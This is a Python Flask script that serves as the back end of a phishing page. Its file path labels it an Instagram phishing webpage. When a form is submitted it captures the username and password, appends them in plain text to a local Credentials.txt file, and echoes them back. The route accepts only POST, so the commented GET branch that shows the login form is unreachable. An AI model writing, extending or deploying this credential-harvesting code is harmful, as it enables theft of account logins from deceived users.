# Import the Flask module and request object from the flask package
from flask import Flask, request, render_template_string

# Create an instance of the Flask class.
# __name__ is a special Python variable that represents the name of the current module.
# Flask uses this to determine the root path of the application.
app = Flask(__name__)

# Define a route for the root URL ("/").
# This will serve the login page.
@app.route('/', methods=['POST'])
def login():
    # Check if the request method is POST (form submission)
    if request.method == 'POST':
        # Extract the username and password from the form data
        username = request.form['username']
        password = request.form['password']

        # Write the credentials in a text file
        with open(r"C:\Users\golup\Documents\Mr. Pandey\Instagram Phising Webpage\Credentials.txt", "a") as file:
            file.write(f"Username: {username}, Password: {password}\n")
        
        # Return a response with the extracted username and password
        return f"Data Recieved! Username: {username}, Password: {password}"        
    
    # If the request method is GET, render the login form
    return render_template_string('''
        <h1>Login Page</h1>
        <form method="POST">
            <label for="username">Username:</label><br>
            <input type="text" id="username" name="username"><br><br>
            <label for="password">Password:</label><br>
            <input type="password" id="password" name="password"><br><br>
            <input type="submit" value="Login">
        </form>
    ''')

# Run the Flask application
if __name__ == '__main__':
    # Run the Flask application in debug mode
    app.run(debug=True)